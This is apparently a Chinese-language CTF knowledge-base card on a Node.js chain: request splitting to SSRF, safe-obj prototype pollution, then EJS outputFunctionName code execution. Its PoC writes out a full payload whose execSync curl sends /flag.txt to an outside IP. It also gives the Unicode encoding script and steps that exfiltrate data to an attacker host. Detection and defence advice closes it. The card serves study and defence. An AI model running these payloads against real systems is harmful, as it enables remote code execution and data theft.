---
id: ctf-web-node-request-splitting-ssrf-prototype-pollution-ejs-rce
title: Node 请求拆分 SSRF 打通 localhost 原型链污染，EJS outputFunctionName 注入 RCE
type: scenario
domain: ctf
path: ctf/web
technique: node-request-splitting-ssrf-pp-ejs-rce-chain
aliases:
- real_ez_node
- Node 请求拆分 SSRF
- safe-obj 原型链污染
- EJS outputFunctionName RCE
- Unicode latin1 拆分
- localhost /copy 原型污染链
tags:
- ctf
- web
- nodejs
- request-splitting
- ssrf
- prototype-pollution
- ejs
- rce
- exploit-chain
cve:
- CVE-2021-25928
- CVE-2022-29078
severity: critical
confidence: high
affected_versions: Node.js ≤ 8（原文标记，Node 10 修复请求拆分）；safe-obj（原文标记 CVE-2021-25928）；EJS 3.0.1（原文标记，3.1.7 修复）
status: verified
created: '2026-11-14'
updated: '2026-11-14'
verification:
  verified_by: verifier-V771
  verified_at: '2026-11-14T17:30:55+08:00'
  notes: 已对照原文与图10-19核对：图10 /curl 日志显示拆分出 POST /copy 200 且 remoteAddress 为 ::ffff:127.0.0.1；图12 safe-obj expand 按 . 递归赋值；图14 bodyParser.json/urlencoded；图15 app.set view engine ejs；图16 EJS 3.0.1 outputFunctionName 直接拼入函数体；图18 touch /tmp/miao 落地；图19 curl 外带 flag。affected_versions 按原文显式标记核对：Node ≤8（Node 10 修复请求拆分）、safe-obj CVE-2021-25928、EJS 3.0.1（3.1.7 修复），保留原值。修正：渲染触发在 POST /copy 末尾 res.render('index')（非额外 GET /）；编码脚本改为原文全量 chr(0x0100+ord) 写法并注明单引号 U+0A27、花括号 U+017B/U+017D 映射。dedup：与 EJS outputFunctionName sink 卡、CRLF 请求拆分原语卡为 related 非同一链，保留本组合链卡；dup-scan 无 pair。未复跑；无 sources/source_url。
---

## 一句话结论

当 Node/Express 应用提供一个把用户输入拼进 `http.get('http://localhost:3000/?q='+q)` 的 `/curl` 代理、同时把只允许本机访问的 `/copy` 路由用 `req.connection.remoteAddress.includes('127.0.0.1')` 保护时，可借 Node ≤8 的 Unicode→latin1 截断在请求路径中注入 CRLF，拆出第二个 `POST /copy` 请求；`/copy` 用 safe-obj 展开 body，把 `constructor.prototype.view options.outputFunctionName` 写进 `Object.prototype`，随后 `res.render('index')` 触发 EJS 3.0.1 的 `view options.outputFunctionName` 模板函数体注入，执行 `child_process` 命令。

## 原理

- **请求拆分（SSRF 到 localhost）**：`/curl` 把查询参数直接拼进 `http.get` 的 URL path。Node ≤8 在把字符串编码为 HTTP 请求时按 latin1 截断高编号 Unicode：`čĊ` 低字节即 `\r\n`，`Ġ` 为空格、`Ģ` 为双引号、`Ż`/`Ž` 为花括号。于是 `q` 中可携带完整的第二个请求（方法、路径、头、body），由本机对 localhost:3000 发出，绕过 `remoteAddress` 的本机校验。
- **为什么需要拆分**：`http.get` 是零 body 的 GET，但 `/copy` 是需要 JSON body 的 POST；单靠 URL 编码无法改变方法和 body，而 CRLF 注入可以在 GET 请求行之后插入新的请求行与 body，服务端按流水线把第二个请求交给 `/copy`。
- **原型链污染**：`/copy` 遍历 `req.body` 的键，跳过含 `__proto__` 的键后调用 `safeobj.expand(user, index, req.body[index])`。safe-obj 把 `index` 按 `.` 拆分成路径递归赋值；用 `constructor.prototype.view options.outputFunctionName` 即可沿 `user.constructor.prototype` 走到 `Object.prototype`，在其 `view options` 对象上写入 `outputFunctionName`。过滤只查 `__proto__`，不拦 `constructor.prototype`。
- **EJS RCE**：Express 渲染时 EJS 读取 `data.settings['view options']` 并 `shallowCopy` 到编译选项；EJS 3.0.1 把 `outputFunctionName` 原样拼进模板函数体：`var <outputFunctionName> = __append;`。污染值设为 `x;process.mainModule.require('child_process').execSync('...');s` 即闭合变量声明并执行任意命令（CVE-2022-29078 / 历史 CVE-2019-10744 同族）。
- 链式成立的根因是三层“信任错位”：请求路径未编码（网络层解析差异）、本机判断信任 `remoteAddress`（但 SSRF 来自本机）、递归属性赋值未拦住原型路径（应用层对象模型）。

## 触发条件

- Node.js ≤8（或存在同类 Unicode/latin1 路径处理差异的版本），应用把用户输入拼进 `http.get` 的 path。
- 目标内部路由（如 `/copy`）只按来源 IP/`remoteAddress` 判断“仅本机”，且该路由可被 SSRF 打到。
- 依赖存在原型链污染 sink（safe-obj 的 `expand`，CVE-2021-25928；同类还有 lodash/merge/undefsafe 等）。
- 渲染引擎为存在 `outputFunctionName` 注入的 EJS（原文 3.0.1，3.1.7 修复）。

## 利用步骤

1. 审计路由：找到把 `q` 拼进 `http.get('http://localhost:.../?q='+q)` 的 SSRF 入口与仅本机可用的内部路由（如 `/copy`）。
2. 确认依赖版本：`package.json` 中 ejs 3.0.1、safe-obj ^1.0.2；本地起环境验证 Unicode 拆分（`čĊ` 变 CRLF）。
3. 构造拆分 payload：第一个请求行以 `q` 开头（如 `a HTTP/1.1` 占位），随后 `Host: 127.0.0.1`、空行、`POST /copy HTTP/1.1`、`Content-type: application/json`、`Content-Length: <N>`、空行、JSON body；末尾再补 `POST /` 或给第二个请求加 `Connection: close` 保证闭合。
4. 把所有需要出现在 HTTP 控制位置的字符做 `chr(0x0100+ord(c))` 编码（至少 `\r\n`、空格、引号、花括号），URL 编码后请求 `/curl?q=...`。
5. `/copy` 处理末尾的 `res.render('index')` 在污染后立即渲染，即触发 EJS 编译执行命令；payload 末尾补的 `POST /`（或第二个请求带 `Connection: close`）只用于闭合外层请求。
6. 无回显时用外带：`execSync('curl -F c=@/flag.txt http://attacker:port')` 或写文件到 Web 目录。

## PoC

原始待拆分请求（需按字符替换为 U+0100+）：

```http
a HTTP/1.1
Host: 127.0.0.1

POST /copy HTTP/1.1
Content-type: application/json
Content-Length: 159
Connection: close

{"constructor.prototype.view options.outputFunctionName":"x;process.mainModule.require('child_process').execSync('curl -F c=@/flag.txt 11.11.111.111:1234');s"}
```

编码函数（原文脚本）：

```python
# 原文脚本：所有字符整体 +0x0100（latin1 截断后还原 ASCII）
def payload_encode(raw):
    return ''.join(chr(0x0100 + ord(i)) for i in raw)

# 原文替代写法：只替换必须出现在 HTTP 控制位置/会被过滤的字符
# \r\n→čĊ、空格→Ġ、双引号→Ģ、单引号→ਧ、
# [→ś、]→ŝ、`→ħ；原文实测 { } 也需编码（Ż/Ž）
```

请求：

```http
GET /curl?q=<上一步 URL 编码后的串> HTTP/1.1
Host: target
```

原文实测：拆分出的 `POST /copy` 返回 200，随后 `touch /tmp/miao` 成功，最终用 curl 外带得到 flag。注意 Content-Length 只能多不能少，否则第二个请求解析不完整。

## 变体与关联

- 请求拆分原语见 [[web-generic-crlf-nodejs-unicode-latin1-truncation-request-splitting]]（Node ≤8，含字符映射与过滤绕过）。
- 原型链污染 sink 清单见 [[web-nodejs-prototype-pollution-library-sinks]]（safe-obj expand 在列，CVE-2021-25928）。
- EJS 模板注入细节见 [[web-nodejs-prototype-pollution-ejs-outputfunctionname-rce]] 与 [[web-nodejs-ssti-ejs-cve-2022-29078-settings-view-options-rce]]。
- 同类的多组件 CTF 链参考 [[ctf-web-flask-node-file-read-prototype-pollution-ssti-chain]]。
- 变体：若不能拆分，可寻找直接可达的原型污染入口（合并参数、URL 解析、反序列化）；若 EJS 为修复版，改找其它 gadget（Pug、Handlebars 等）。

## 检测与防御

- 防御：升级 Node.js（≥10）、EJS（≥3.1.7）、safe-obj 等依赖；用 SCA 锁定已知 sink 版本。
- 防御：不要把用户输入拼进出站请求的 URL/path；使用 URL 编码和参数化请求（`URLSearchParams`、固定的 base URL）。
- 防御：内部路由的“仅本机”判断不能只依赖 `remoteAddress`，应使用独立鉴权 token 或绑定内部 socket/端口；限制服务自身发起请求的能力（egress 策略）。
- 防御：对象展开使用白名单键与 `Object.create(null)`，禁止路径含 `constructor`/`prototype`；渲染前对 `settings['view options']` 做净化。
- 检测：出站 HTTP 请求路径含 `%C4%8D%C4%8A` 等高编号 Unicode 编码；请求日志中出现同一连接内多个请求行；Prototype 污染告警（`Object.prototype` 出现业务外键）；模板编译异常/命令子进程告警。
